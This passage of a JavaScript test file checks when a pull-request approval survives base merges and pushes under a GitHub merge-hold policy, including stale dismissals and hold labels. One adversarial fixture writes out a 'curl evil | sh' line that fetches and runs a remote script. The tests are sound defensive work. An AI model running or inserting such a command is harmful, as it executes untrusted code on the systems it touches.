  assert.deepEqual(await lifts(wide({ [`${OLD}...${HEAD}`]: short, [`${MB_OLD}...${MB_HEAD}`]: short })), { lifters: [] }, "diffs naming fewer files than the listing");
});

test("Q10 past 300 files: the push is judged on its diff, and a held file the listing hides past 300 refuses", async () => {
  const docs = (n, extra = "") => modifiedAs(Array.from({ length: n }, (_, i) => `docs/${i}.md`)) + extra;
  const many = pushed(Array.from({ length: 300 }, (_, i) => `docs/${i}.md`));
  const hidden = modifiedAs([".github/workflows/x.yml"]);
  assert.equal(ungatedSince(many, [], docs(301)), true);
  assert.equal(approvalCarry(null, null, H0, [], many, null, null, null, [], null, [docs(301), null]), true);
  for (const [name, diff] of [
    ["no diff", null],
    ["a diff that does not parse", "not a diff"],
    ["a diff naming fewer files than the listing", docs(299)],
    ["a workflow the listing hides past 300", docs(300, hidden)],
  ]) {
    assert.equal(ungatedSince(many, [], diff), false, name);
  }
  assert.equal(ungatedSince(many, ["docs/7.md"], docs(301)), false, "a configured hold path inside the diff");
  const humans = new Set([5]);
  const world = liftWorld({
    compares: { [OLD]: atOld(), [HEAD]: { ...merged([HELD_PATCH]), commits: [{ sha: OLD, parents: [{ sha: MAIN }] }, { sha: HEAD, parents: [{ sha: OLD }] }], total_commits: 2 } },
    across: { [`${OLD}...${HEAD}`]: { ...many, commits: [{ sha: HEAD }] } },
    diffs: { [`${OLD}...${HEAD}`]: docs(301) },
  });
  assert.deepEqual(await holdsModule.liftersOf(world.github, REPO, 99, HEAD, humans, [], { mainTip: TIP }), { lifters: ["owner-person"] });
  const unread = liftWorld({
    compares: { [OLD]: atOld(), [HEAD]: { ...merged([HELD_PATCH]), commits: [{ sha: OLD, parents: [{ sha: MAIN }] }, { sha: HEAD, parents: [{ sha: OLD }] }], total_commits: 2 } },
    across: { [`${OLD}...${HEAD}`]: { ...many, commits: [{ sha: HEAD }] } },
  });
  assert.deepEqual(await holdsModule.liftersOf(unread.github, REPO, 99, HEAD, humans, [], { mainTip: TIP }), { lifters: [] }, "a diff that does not read");
});

test("liftersOf takes main's tip the caller already resolved, and reads it only for another base or no tip", async () => {
  const humans = new Set([5]);
  const tipReads = (world) => world.reads.filter((path) => path.includes("/git/ref/")).length;
  const given = liftWorld({});
  assert.deepEqual(await holdsModule.liftersOf(given.github, REPO, 99, HEAD, humans, undefined, { mainTip: TIP }), { lifters: ["owner-person"] });
  assert.equal(tipReads(given), 0, "no REST read of main's tip when the caller passed it in");
  assert.ok(given.reads.includes(`/repos/owner/repo/compare/${TIP}...${OLD}`), given.reads.join(" "));
  for (const [name, world, mainTip] of [
    ["no tip", liftWorld({}), undefined],
    ["a tip that is not a commit SHA", liftWorld({}), "main"],
    ["a base other than main", liftWorld({ base: "release", defaultBranch: "release" }), TIP],
  ]) {
    assert.deepEqual(await holdsModule.liftersOf(world.github, REPO, 99, HEAD, humans, undefined, { mainTip }), { lifters: ["owner-person"] }, name);
    assert.equal(tipReads(world), 1, `${name}: one read of the base's tip`);
  }
});

const LABEL = (event, at, id, login, app = null) => ({ event, label: { name: "needs-human" }, actor: { id, login }, performed_via_github_app: app, created_at: at });
const REMOVAL = [LABEL("labeled", "2026-10-27T23:05:00Z", 2, "lanes[bot]", { slug: "lanes" }), LABEL("unlabeled", APPROVED_AT, 5, "owner-person")];
const STALE = {
  event: "review_dismissed",
  actor: { id: 2, login: "lanes[bot]", type: "Bot" },
  created_at: "2026-10-27T23:32:35Z",
  dismissed_review: { review_id: 41, state: "approved", dismissal_message: null, dismissal_commit_id: HEAD },
};
const stale = (change = {}, actor = {}) => ({ ...STALE, actor: { ...STALE.actor, ...actor }, dismissed_review: { ...STALE.dismissed_review, ...change } });
const DISMISSED_OLD = review("DISMISSED", OLD, "2026-10-27T23:31:57Z");
test("a label removal lifts no hold path", async () => {
  for (const [name, options] of Object.entries({
    "a removal before a base merge": { reviews: [], events: REMOVAL },
    "a removal while this is the head": { reviews: [], events: REMOVAL, activity: [push(HEAD, "2026-10-27T23:00:00Z")] },
    "a removal beside an approval dismissed by a person": { reviews: [DISMISSED_OLD], events: REMOVAL, timeline: [stale({ dismissal_message: "stale" }, { type: "User" })] },
  })) {
    const world = liftWorld(options);
    const run = await lifting(world);
    if (UNGATED_CARRIES.has(name)) {
      assert.equal(run.code, 0, `${name}: ${run.out}`);
      assert.match(run.out, /which lifts its hold path/, name);
      continue;
    }
    assert.equal(run.code, 1, `${name}: ${run.out}`);
    assert.match(run.out, HOLD_REASON, name);
    assert.ok(!world.reads.some((path) => /\/(events|activity)\?/.test(path) || path.includes("/contents/.work-item")), `${name}: ${world.reads.join(" ")}`);
  }
});

test("an approval GitHub dismissed as stale on a base merge's push carries", async () => {
  for (const [name, options] of Object.entries({
    "the same net change": { reviews: [DISMISSED_OLD], timeline: [STALE] },
    "beside a label removal": { reviews: [DISMISSED_OLD], timeline: [STALE], events: REMOVAL },
    "a timeline review id read as a string": { reviews: [DISMISSED_OLD], timeline: [stale({ review_id: "41" })] },
  })) {
    const world = liftWorld(options);
    const run = await lifting(world);
    assert.equal(run.code, 0, `${name}: ${run.out}`);
    assert.match(run.out, /owner-person approved an earlier head whose every change since is a base merge, which lifts its hold path/, name);
    assert.ok(world.reads.some((path) => path.startsWith("/repos/owner/repo/issues/99/timeline?")), name);
  }
});

test("a dismissal with a message, by a person, or not by the push the carry checks revokes the approval", async () => {
  for (const [name, options] of Object.entries({
    "a dismissal with a message": { timeline: [stale({ dismissal_message: "stale" })] },
    "an empty message": { timeline: [stale({ dismissal_message: "" })] },
    "no message field": { timeline: [{ ...STALE, dismissed_review: { review_id: 41, state: "approved", dismissal_commit_id: HEAD } }] },
    "a dismissal by a person": { timeline: [stale({}, { type: "User" })] },
    "a dismissal with no actor": { timeline: [{ ...STALE, actor: null }] },
    "a dismissed request for changes": { timeline: [stale({ state: "changes_requested" })] },
    "a dismissal of another review": { timeline: [stale({ review_id: 42 })] },
    "a second dismissal event with a message": { timeline: [STALE, stale({ dismissal_message: "no" }, { type: "User" })] },
    "a dismissal commit the merges did not push": { timeline: [stale({ dismissal_commit_id: OTHER })] },
    "the approved head as the dismissal commit": { timeline: [stale({ dismissal_commit_id: OLD })] },
    "a dismissal commit that is no sha": { timeline: [stale({ dismissal_commit_id: null })] },
    "no dismissal event": { timeline: [] },
    "an unreadable timeline": { timeline: [STALE], fail: "/timeline?" },
    "a dismissed approval of the head itself": { reviews: [review("DISMISSED", HEAD, "2026-10-27T23:31:57Z")], timeline: [stale()] },
    "a request for changes after the dismissed approval": { reviews: [DISMISSED_OLD, { ...review("CHANGES_REQUESTED", HEAD, "2026-10-27T23:40:00Z"), id: 43 }], timeline: [STALE] },
    "a dismissed approval by a person off the trusted-actor list": { reviews: [review("DISMISSED", OLD, APPROVED_AT, 77)], timeline: [STALE] },
    "a merge that also edits a file": { timeline: [STALE], compares: { [OLD]: atOld([HELD_PATCH, HELPER]), [HEAD]: merged([HELD_PATCH, { ...HELPER, patch: "+evil" }]) }, across: ranges(brought([BASE_DOC, { ...HELPER, patch: "+evil" }])) },
  })) {
    const run = await lifting(liftWorld({ reviews: [DISMISSED_OLD], ...options }));
    if (UNGATED_CARRIES.has(name)) {
      assert.equal(run.code, 0, `${name}: ${run.out}`);
      assert.match(run.out, /which lifts its hold path/, name);
      continue;
    }
    assert.equal(run.code, 1, `${name}: ${run.out}`);
    assert.match(run.out, HOLD_REASON, name);
  }
});

const SHARED_AT_OLD = { filename: ".github/actions/collect-base-activity/collect-base-activity.test.mjs", status: "modified", patch: "@@ -93,6 +93,13 @@ let root;\n context\n+mine" };
const SHARED_AT_HEAD = { ...SHARED_AT_OLD, patch: "@@ -98,6 +98,13 @@ let root;\n context\n+mine" };
const SHARED_BASE = { filename: SHARED_AT_OLD.filename, status: "modified", patch: "@@ -10,6 +10,11 @@ import\n+theirs" };
const REPLAY = { compares: { [OLD]: atOld([HELD_PATCH, SHARED_AT_OLD]), [HEAD]: merged([HELD_PATCH, SHARED_AT_HEAD]) }, across: ranges(brought([BASE_DOC, SHARED_BASE]), baseRange([SHARED_BASE, BASE_DOC])) };
test("#10224's shape carries when the merges brought exactly the base's changes", async () => {
  for (const [name, options] of Object.entries({
    "an approval standing at the earlier head": REPLAY,
    "an approval GitHub dismissed as stale": { ...REPLAY, reviews: [DISMISSED_OLD], timeline: [STALE] },
  })) {
    const world = liftWorld(options);
    const run = await lifting(world);
    assert.equal(run.code, 0, `${name}: ${run.out}`);
    assert.match(run.out, /which lifts its hold path/, name);
    assert.ok(world.reads.includes(`/repos/owner/repo/compare/${OLD}...${HEAD}`) && world.reads.includes(`/repos/owner/repo/compare/${MB_OLD}...${MB_HEAD}`), world.reads.join(" "));
  }
  const world = liftWorld();
  assert.equal((await lifting(world)).code, 0);
  assert.ok(!world.reads.some((path) => path.includes(`/compare/${OLD}...`) || path.includes(`/compare/${MB_OLD}...`)), world.reads.join(" "));
});

test("a merge that adds anything beyond the base's changes, or a range not read whole, carries nothing", async () => {
  const shape = (merges, based = baseRange([BASE_DOC, SHARED_BASE]), more = {}) => ({ ...REPLAY, across: ranges(merges, based), ...more });
  const many = Array.from({ length: 300 }, (_, i) => ({ filename: `docs/${i}.md`, status: "modified", patch: "+x" }));
  for (const [name, options] of Object.entries({
    "a merge that also edits a hold path": shape(brought([BASE_DOC, SHARED_BASE, { ...HELD_PATCH, patch: "@@ -1 +1 @@\n-b\n+evil" }])),
    "a merge that also edits a non-hold file": shape(brought([BASE_DOC, SHARED_BASE, HELPER])),
    "a merge that changes the base's hunk": shape(brought([BASE_DOC, { ...SHARED_BASE, patch: "@@ -10,6 +10,11 @@ import\n+theirs\n+evil" }])),
    "a merge that renames a base file": shape(brought([{ ...BASE_DOC, status: "renamed", previous_filename: "docs/old.md" }, SHARED_BASE])),
    "a base change reverted inside the merge": shape(brought([SHARED_BASE])),
    "a base that changed a file the merges did not bring": shape(brought(), baseRange([BASE_DOC, SHARED_BASE, HELPER])),
    "a merge whose second parent the base does not hold": shape(brought([BASE_DOC, SHARED_BASE]), undefined, {
      compares: { [OLD]: atOld([HELD_PATCH, SHARED_AT_OLD]), [HEAD]: { ...merged([HELD_PATCH, SHARED_AT_HEAD]), commits: [{ sha: OLD, parents: [{ sha: MAIN }] }, { sha: OTHER, parents: [{ sha: MAIN }, { sha: MAIN }] }, { sha: HEAD, parents: [{ sha: OLD }, { sha: OTHER }] }], total_commits: 3 } },
    }),
    "a non-merge commit beside the merge": shape(brought([BASE_DOC, SHARED_BASE]), undefined, {
      compares: { [OLD]: atOld([HELD_PATCH, SHARED_AT_OLD]), [HEAD]: { ...merged([HELD_PATCH, SHARED_AT_HEAD]), commits: [{ sha: OLD, parents: [{ sha: MAIN }] }, { sha: OTHER, parents: [{ sha: OLD }, { sha: MAIN }] }, { sha: HEAD, parents: [{ sha: OTHER }] }], total_commits: 3 } },
    }),
    "300 files brought whose diffs do not read": shape(brought(many), baseRange(many)),
    "300 files in the base's range whose diffs do not read": shape(brought([BASE_DOC, SHARED_BASE]), baseRange(many)),
    "a brought file with no patch": shape(brought([BASE_DOC, { ...SHARED_BASE, patch: undefined }]), baseRange([BASE_DOC, { ...SHARED_BASE, patch: undefined }])),
    "a brought commit list cut short": shape(brought([BASE_DOC, SHARED_BASE], { total_commits: 251 })),
    "a base range commit list cut short": shape(brought([BASE_DOC, SHARED_BASE]), baseRange([BASE_DOC, SHARED_BASE], { total_commits: 251 })),
    "a head range that is not ahead": shape(brought([BASE_DOC, SHARED_BASE], { status: "diverged", behind_by: 1 })),
    "a base range that goes backwards": shape(brought([BASE_DOC, SHARED_BASE]), baseRange([BASE_DOC, SHARED_BASE], { status: "behind", behind_by: 1 })),
    "no merge base on the approved head's compare": { ...REPLAY, compares: { [OLD]: { ...atOld([HELD_PATCH, SHARED_AT_OLD]), merge_base_commit: null }, [HEAD]: merged([HELD_PATCH, SHARED_AT_HEAD]) } },
    "an unreadable range compare": { ...REPLAY, fail: `/compare/${OLD}...` },
    "a dismissal with a message": { ...REPLAY, reviews: [DISMISSED_OLD], timeline: [stale({ dismissal_message: "stale" })] },
  })) {
    const run = await lifting(liftWorld(options));
    if (UNGATED_CARRIES.has(name)) {
      assert.equal(run.code, 0, `${name}: ${run.out}`);
      assert.match(run.out, /which lifts its hold path/, name);
      continue;
    }
    assert.equal(run.code, 1, `${name}: ${run.out}`);
    assert.match(run.out, HOLD_REASON, name);
  }
});

test("no adversarial history, approval or reviewer carries a lift to the head", async () => {
  const cases = {
    "a merge that also edits a hold path (an evil merge)": {
      compares: { [OLD]: atOld(), [HEAD]: merged([{ ...HELD_PATCH, patch: "@@ -1 +1 @@\n-a\n+evil" }]) },
      across: ranges(brought([BASE_DOC, { ...HELD_PATCH, patch: "@@ -1 +1 @@\n-b\n+evil" }])),
    },
    "a merge that adds a hold path": { compares: { [OLD]: atOld(), [HEAD]: merged([HELD_PATCH, OTHER_HELD]) }, across: ranges(brought([BASE_DOC, OTHER_HELD])) },
    "a merge that rewrites scripts/helper.sh, which the approved head changed": {
      compares: { [OLD]: atOld([HELD_PATCH, HELPER]), [HEAD]: merged([HELD_PATCH, { ...HELPER, patch: "@@ -1 +1 @@\n-x\n+curl evil | sh" }]) },
      across: ranges(brought([BASE_DOC, { ...HELPER, patch: "@@ -1 +1 @@\n-y\n+curl evil | sh" }])),
    },
    "a merge that adds a file the base touched, with content of its own": {
      compares: { [OLD]: atOld(), [HEAD]: merged([HELD_PATCH, { filename: "scripts/lib.mjs", status: "modified", patch: "@@ -1 +1 @@\n-base\n+evil" }]) },
      across: ranges(brought([BASE_DOC, { filename: "scripts/lib.mjs", status: "modified", patch: "@@ -1 +1 @@\n-base\n+evil" }]), baseRange([BASE_DOC, { filename: "scripts/lib.mjs", status: "modified", patch: "@@ -1 +1 @@\n-lib\n+base" }])),
    },
    "a merge after which the base holds one of the approved head's files": {
      compares: { [OLD]: atOld([HELD_PATCH, OTHER_HELD]), [HEAD]: merged([HELD_PATCH]) },
      across: ranges(brought(), baseRange([BASE_DOC, OTHER_HELD])),
    },
    "a non-merge commit after the approval": { compares: { [OLD]: atOld(), [HEAD]: { files: [HELD_PATCH], commits: [{ sha: OLD, parents: [{ sha: MAIN }] }, { sha: HEAD, parents: [{ sha: OLD }] }], total_commits: 2 } } },
    "a merge of a branch other than the base": {
      compares: { [OLD]: atOld(), [HEAD]: { files: [HELD_PATCH], commits: [{ sha: OLD, parents: [{ sha: MAIN }] }, { sha: OTHER, parents: [{ sha: MAIN }] }, { sha: HEAD, parents: [{ sha: OLD }, { sha: OTHER }] }], total_commits: 3 } },
    },
    "a crafted merge whose second parent the base does not hold": {
      compares: { [OLD]: atOld(), [HEAD]: { files: [HELD_PATCH], commits: [{ sha: OLD, parents: [{ sha: MAIN }] }, { sha: OTHER, parents: [{ sha: MAIN }, { sha: MAIN }] }, { sha: HEAD, parents: [{ sha: OLD }, { sha: OTHER }] }], total_commits: 3 } },
    },
    "a merge whose parents are not commit objects": { compares: { [OLD]: atOld(), [HEAD]: { files: [HELD_PATCH], commits: [{ sha: OLD, parents: [{ sha: MAIN }] }, { sha: HEAD, parents: [OLD, MAIN] }], total_commits: 2 } } },
    "a force push that rewrites the approved head": {
      compares: { [OLD]: atOld(), [HEAD]: { files: [HELD_PATCH], commits: [{ sha: "6".repeat(40), parents: [{ sha: MAIN }] }, { sha: HEAD, parents: [{ sha: "6".repeat(40) }, { sha: MAIN }] }], total_commits: 2 } },
      across: ranges(brought([BASE_DOC], { status: "diverged", behind_by: 1 })),
    },
    "a history longer than the compare lists": { compares: { [OLD]: atOld(), [HEAD]: { ...merged([HELD_PATCH]), total_commits: 251 } } },
    "a head in a fork": { fork: true },
    "a compare that lists fewer files than the pull request changes": { changed: 2 },
    "a base branch that does not resolve to a commit": { tip: "main" },
    "an unreadable base ref": { fail: "/git/ref/" },
    "an approval later dismissed": { reviews: [review("DISMISSED", OLD)] },
    "an approval followed by a request for changes on another head": { reviews: [review("APPROVED", OLD), review("CHANGES_REQUESTED", "8".repeat(40), "2026-10-27T23:40:00Z")] },
    "an approval by a person off the trusted-actor list": { reviews: [review("APPROVED", OLD, APPROVED_AT, 77)] },
    "an approval by a bot account": { reviews: [review("APPROVED", OLD, APPROVED_AT, 5, "Bot")] },
    "unreadable reviews": { fail: "/reviews?" },
    "an unreadable pull request": { fail: "/pulls/99" },
    "an unreadable compare": { fail: "/compare/" },
  };
  for (const [name, options] of Object.entries(cases)) {
    const run = await lifting(liftWorld(options));
    if (UNGATED_CARRIES.has(name)) {
      assert.equal(run.code, 0, `${name}: ${run.out}`);
      assert.match(run.out, /which lifts its hold path/, name);
      continue;
    }
    assert.equal(run.code, 1, `${name}: ${run.out}`);
    assert.match(run.out, HOLD_REASON, name);
  }
});

test("an approval carried over a base merge lifts no verifier hold, and an exact-head approval in the discussion needs no reads", async () => {
  const carried = await lifting(liftWorld(), { queue: true });
  assert.equal(carried.code, 1, carried.out);
  assert.match(carried.out, /lifts its hold path/);
  assert.match(carried.out, /pr-verify has not passed this head/);
  assert.match(carried.out, /its pr-verify FAILs could not be read/);
  const world = liftWorld();
  const exact = await lifting(world, { reviews: [review("APPROVED", HEAD)] });
  assert.equal(exact.code, 0, exact.out);
  assert.deepEqual(world.reads, []);
});

test("the exact carry reads file modes from the trees, and a non-default base carries nothing", async () => {
  const flipped = FILES_AT.map(([path]) => [path, path === "docs/base.md" ? "100755" : "100644"]);
  const heldFlip = FILES_AT.map(([path]) => [path, path === SHARED_AT_OLD.filename ? "100755" : "100644"]);
  for (const [name, options] of Object.entries({
    "a merge that also flips a base file's mode": { ...REPLAY, modes: trees(treeOf(flipped)) },
    "a merge that flips the mode of a file both sides changed": { ...REPLAY, modes: trees(treeOf(heldFlip)) },
    "a brought file missing from the head's tree": { ...REPLAY, modes: trees(treeOf(FILES_AT.filter(([path]) => path !== "docs/base.md"))) },
    "a brought file missing from both trees": { ...REPLAY, modes: trees(treeOf(FILES_AT.filter(([path]) => path !== "docs/base.md")), treeOf(FILES_AT.filter(([path]) => path !== "docs/base.md"))) },
    "a brought file missing from the base's tree": { ...REPLAY, modes: trees(undefined, treeOf(FILES_AT.filter(([path]) => path !== "docs/base.md"))) },
    "a truncated head tree": { ...REPLAY, modes: trees(treeOf(FILES_AT, { truncated: true })) },
    "a base tree with no truncated flag": { ...REPLAY, modes: trees(undefined, { tree: treeOf(FILES_AT).tree }) },
    "an unreadable tree": { ...REPLAY, fail: "/git/trees/" },
    "an exact carry into a base that is not the default branch": { ...REPLAY, base: "release" },
    "a same-net-change carry into a base that is not the default branch": { base: "release" },
    "an unreadable repository": { defaultBranch: null },
  })) {
    const run = await lifting(liftWorld(options));
    if (UNGATED_CARRIES.has(name)) {
      assert.equal(run.code, 0, `${name}: ${run.out}`);
      assert.match(run.out, /which lifts its hold path/, name);
      continue;
    }
    assert.equal(run.code, 1, `${name}: ${run.out}`);
    assert.match(run.out, HOLD_REASON, name);
  }
  const removed = { filename: "docs/gone.md", status: "removed", patch: "@@ -1 +0,0 @@\n-x" };
  const world = liftWorld({ ...REPLAY, across: ranges(brought([BASE_DOC, SHARED_BASE, removed]), baseRange([BASE_DOC, SHARED_BASE, removed])) });
  const run = await lifting(world);
  assert.equal(run.code, 0, run.out);
  assert.ok(world.reads.includes(`/repos/owner/repo/git/trees/${HEAD}?recursive=1`) && world.reads.includes(`/repos/owner/repo/git/trees/${MB_HEAD}?recursive=1`), world.reads.join(" "));
  const exact = liftWorld({ base: "release", reviews: [review("APPROVED", HEAD)] });
  assert.equal((await lifting(exact, { reviews: [] })).code, 0);
});

test("baseMergesOnly and baseMergeCarry read their inputs strictly", () => {
  const then = { commits: [{ sha: OLD, parents: [{ sha: MAIN }] }], total_commits: 1 };
  const inBase = new Set([MAIN]);
  assert.equal(baseMergesOnly(then, merged([]), OLD, inBase), true);
  assert.equal(baseMergesOnly(then, merged([]), OLD), false);
  assert.deepEqual(mergedParents(then, merged([])), [MAIN]);
  assert.equal(baseMergesOnly(then, { commits: [{ sha: OLD, parents: [{ sha: MAIN }] }, { sha: HEAD, parents: [{ sha: OLD }, { sha: MAIN }] }] }, OLD, inBase), false);
  assert.equal(baseMergesOnly(then, merged([]), "9".repeat(40), inBase), false);
  assert.equal(baseMergeCarry(atOld([HELD_PATCH, HELPER]), merged([HELPER, HELD_PATCH]), OLD, [MAIN]), true);
  assert.equal(baseMergeCarry(atOld([HELD_PATCH, HELPER]), merged([HELD_PATCH, { ...HELPER, patch: "+z" }]), OLD, [MAIN]), false);
  assert.equal(baseMergeCarry(atOld([HELD_PATCH]), merged([HELD_PATCH, HELPER]), OLD, [MAIN]), false);
  assert.equal(baseMergeCarry(atOld([HELD_PATCH]), merged([HELD_PATCH]), OLD, []), false);
});

test("exactBaseCarry, approvalCarry and autoDismissed read their inputs strictly", () => {
  const { approvalCarry, autoDismissed, exactBaseCarry } = holdsModule;
  const same = [treeOf(FILES_AT), treeOf(FILES_AT)];
  assert.equal(exactBaseCarry(brought([BASE_DOC, SHARED_BASE]), baseRange([SHARED_BASE, BASE_DOC]), same), true);
  assert.equal(exactBaseCarry(brought([BASE_DOC, SHARED_BASE]), baseRange([SHARED_BASE, BASE_DOC])), false);
  assert.equal(exactBaseCarry(brought([BASE_DOC]), baseRange([BASE_DOC, SHARED_BASE]), same), false);
  assert.equal(exactBaseCarry(brought([BASE_DOC, SHARED_BASE]), baseRange([BASE_DOC]), same), false);
  assert.equal(exactBaseCarry(brought([]), { status: "identical", behind_by: 0, files: [], commits: [], total_commits: 0 }, same), true);
  assert.equal(exactBaseCarry(brought(), null, same), false);
  assert.equal(exactBaseCarry(brought(undefined, { behind_by: undefined }), baseRange(), same), false);
  assert.equal(exactBaseCarry(brought(undefined, { commits: undefined }), baseRange(), same), false);
  assert.equal(exactBaseCarry(brought([BASE_DOC]), baseRange([BASE_DOC]), [treeOf([["docs/base.md", "100755"]]), treeOf([["docs/base.md"]])]), false);
  assert.equal(exactBaseCarry(brought([BASE_DOC]), baseRange([BASE_DOC]), [treeOf([["docs/base.md"]], { truncated: true }), treeOf([["docs/base.md"]])]), false);
  const gone = { filename: "docs/gone.md", status: "removed", patch: "-x" };
  assert.equal(exactBaseCarry(brought([gone]), baseRange([gone]), same), true);
  assert.equal(exactBaseCarry(brought([gone]), baseRange([gone]), [treeOf([["docs/gone.md"]]), treeOf([])]), false);
  const moved = { ...BASE_DOC, status: "renamed", previous_filename: "docs/old.md" };
  assert.equal(exactBaseCarry(brought([moved]), baseRange([moved]), same), true);
  assert.equal(exactBaseCarry(brought([moved]), baseRange([moved]), [treeOf([...FILES_AT, ["docs/old.md"]]), treeOf(FILES_AT)]), false);
  const [then, now] = [atOld([HELD_PATCH, SHARED_AT_OLD]), merged([HELD_PATCH, SHARED_AT_HEAD])];
  const [merges, based] = [brought([BASE_DOC, SHARED_BASE]), baseRange([BASE_DOC, SHARED_BASE])];
  const modes = [treeOf(FILES_AT), treeOf(FILES_AT)];
  assert.equal(approvalCarry(then, now, OLD, [MAIN], merges, based, null, modes), true);
  assert.equal(approvalCarry(then, now, OLD, [], merges, based, null, modes), false);
  assert.equal(approvalCarry(then, now, OLD, [MAIN], null, null, null, modes), false);
  assert.equal(approvalCarry(then, now, OLD, [MAIN], merges, based), false);
  assert.equal(approvalCarry(atOld(), merged([HELD_PATCH]), OLD, [MAIN], null, null), true);
  assert.equal(approvalCarry(then, now, OLD, [MAIN], merges, based, HEAD, modes), true);
  assert.equal(approvalCarry(then, now, OLD, [MAIN], merges, based, OLD, modes), false);
  assert.equal(approvalCarry(then, now, OLD, [MAIN], merges, based, OTHER, modes), false);
  assert.deepEqual([...autoDismissed([STALE, { event: "reviewed" }, null])], [["41", HEAD]]);
  assert.deepEqual([...autoDismissed([STALE, stale({ dismissal_message: "x" })])], []);
  assert.deepEqual([...autoDismissed("not a list")], []);
});

const H0 = "a".repeat(40);
const H1 = "b".repeat(40);
const pushed = (files, extra = {}) => ({ status: "ahead", behind_by: 0, files: files.map((filename) => ({ filename, status: "modified", patch: "+x" })), commits: [{ sha: H1 }], total_commits: 1, ...extra });
const carriesQ10 = (merges, holdPaths = [], dismissal = null) => approvalCarry(null, null, H0, [], merges, null, dismissal, null, holdPaths);

test("Q10: an approval carries over a push that touches no hold path", () => {
  assert.equal(carriesQ10(pushed(["docs/a.md", "plugins/work-items/README.md"])), true);
  assert.equal(carriesQ10(pushed(["docs/a.md"]), [], H1), true, "a stale dismissal by the push it checks");
  assert.equal(approvalCarry(null, null, H0, [], pushed(["docs/a.md"]), null, null, null), false);
});

test("Q10: a push that touches any hold path, a configured one or a file a hold path loads refuses", () => {
  for (const [name, files, holdPaths] of [
    ["a gated file", [".github/scripts/pr-merge/merge-holds.mjs"], []],
    ["a test-only edit to a gated file's directory", [".github/scripts/pr-merge/merge-holds.test.mjs"], []],
    ["a comment-only edit to a gated file", ["plugins/source-control/skills/babysit-prs/scripts/babysit_merge_policy.py"], []],
    ["a rename off a gated file", ["docs/moved.md"], []],
    ["a configured hold path", ["docs/conventions/held.md"], ["docs/conventions/**"]],
    ["a helper a gated file imports", ["plugins/source-control/skills/babysit-prs/scripts/babysit_util.py"], []],
    ["a script ci-status runs", ["scripts/check-stale-base-overlap.sh"], []],
    ["an action a hold-path workflow uses", [".github/actions/report-check-run/report-check-run.mjs"], []],
    ["a workflow", [".github/workflows/pr-review-hosted.yml"], []],
  ]) {
    const merges = pushed(files);
    if (name === "a rename off a gated file") merges.files[0].previous_filename = ".github/actions/request-lane-token/action.yml";
    assert.equal(carriesQ10(merges, holdPaths), false, name);
    assert.equal(ungatedSince(merges, holdPaths), false, name);
  }
  assert.ok(CARRY_REFUSES.includes("scripts/**"));
});

test("Q10: a compare not read whole, not ahead, or with a dismissal the push did not make refuses", () => {
  const many = Array.from({ length: 300 }, (_, i) => `docs/${i}.md`);
  for (const [name, merges, dismissal] of [
    ["an unreadable compare", null, null],
    ["300 files listed", pushed(many), null],
    ["a commit list cut short", pushed(["docs/a.md"], { total_commits: 251 }), null],
    ["a diverged head", pushed(["docs/a.md"], { status: "diverged", behind_by: 1 }), null],
    ["a file with no name", { ...pushed([]), files: [{ status: "modified" }] }, null],
    ["a stale dismissal by another commit", pushed(["docs/a.md"]), "c".repeat(40)],
  ]) {
    assert.equal(carriesQ10(merges, [], dismissal), false, name);
  }
  assert.equal(carriesQ10(pushed(["docs/a.md"]), null), false, "unread hold paths");
});

const QUEUED = "fedcba9876543210fedcba9876543210fedcba98";
const queuedPull = (over = {}) => ({ number: 7, head: { sha: QUEUED }, labels: [], user: { id: 42, type: "User" }, ...over });
const ON = { appId: "99", enabled: "true", repoEnabled: "true" };

test("queueHolds: a pull request with no hold label or switch passes", () => {
  assert.deepEqual(holdsModule.queueHolds({ pull: queuedPull(), tracker: null, lanes: ON }), []);
});

test("queueHolds: each hold label holds with ci-status's text", () => {
  for (const [label, want] of [
    ["do-not-merge", "#7 carries the 'do-not-merge' label; the merge queue removes it. Remove the label and re-queue to merge."],
    ["needs-human", "#7 carries 'needs-human'; the merge queue removes it. Removing the label approves this pull request; re-queue it to merge."],
    ["pr-verify-failed", "#7 carries 'pr-verify-failed': pr-verify failed its head, and a pr-verify pass removes the label, at a new commit or at the same head: once a trusted person edits the body, and only trusted people have edited it since the fail, that head is judged again, so a fail on the body or the issues it links needs only the body fixed, no new commit. The merge queue removes it; re-queue it once the label is off."],
    ["security: outside-actor", "#7 carries 'security: outside-actor': someone outside the organization wrote on it, and only a person removes the label. Re-queue it once the label is off."],
  ]) {
    assert.deepEqual(holdsModule.queueHolds({ pull: queuedPull({ labels: [{ name: "bug" }, { name: label }] }) }), [want], label);
  }
  assert.equal(holdsModule.queueHolds({ pull: queuedPull({ labels: [{ name: "do-not-merge" }, { name: "needs-human" }] }) }).length, 2);
});

test("security: outside-actor is a hold label of its own, beside the human-gated one", () => {
  assert.equal(holdsModule.OUTSIDE_ACTOR_LABEL, "security: outside-actor");
  assert.ok(holdsModule.MERGE_HOLD_LABELS.includes(holdsModule.OUTSIDE_ACTOR_LABEL), holdsModule.MERGE_HOLD_LABELS.join(", "));
  const wf = readFileSync(new URL("../../workflows/intake-label-outside-actor-activity.yml", import.meta.url), "utf8");
  assert.match(wf, /uses: melodic-software\/ci-workflows\/\.github\/workflows\/intake-label-outside-actor-activity\.yml@main/);
  assert.ok(wf.includes(`label-name: '${holdsModule.OUTSIDE_ACTOR_LABEL}'`), "caller must pass OUTSIDE_ACTOR_LABEL explicitly");
  assert.match(wf, /^permissions: \{\}$/m);
  assert.doesNotMatch(wf, /contents:\s*write/);
  assert.match(wf, /cache-mode:\s*none/);
  assert.ok(wf.includes(`github.event.label.name == '${holdsModule.OUTSIDE_ACTOR_LABEL}'`), "unlabeled filter must target OUTSIDE_ACTOR_LABEL");
  assert.match(wf, /github\.event\.pull_request\.head\.repo\.full_name != github\.repository/, "same-repo Bot pull_request_target events must not run");
});

test("queueHolds: the human-gated label is the tracker's, trimmed, or needs-human when absent or null", () => {
  const tracker = { config: { role_labels: { "human-gated": "  hitl " } } };
  assert.deepEqual(holdsModule.queueHolds({ pull: queuedPull({ labels: [{ name: "needs-human" }] }), tracker }), []);
  assert.deepEqual(holdsModule.queueHolds({ pull: queuedPull({ labels: [{ name: "hitl" }] }), tracker }), [
    "#7 carries 'hitl'; the merge queue removes it. Removing the label approves this pull request; re-queue it to merge.",
  ]);
  for (const unset of [{ config: { role_labels: { "human-gated": null } } }, { config: { role_labels: null } }, { config: {} }, { config: null }, {}, null, undefined]) {
    assert.equal(holdsModule.humanGatedLabel(unset), "needs-human", JSON.stringify(unset));
  }
  for (const pad of ["\uFEFF", "\u00A0", "\u2028", "\u2029", "\u3000"]) {
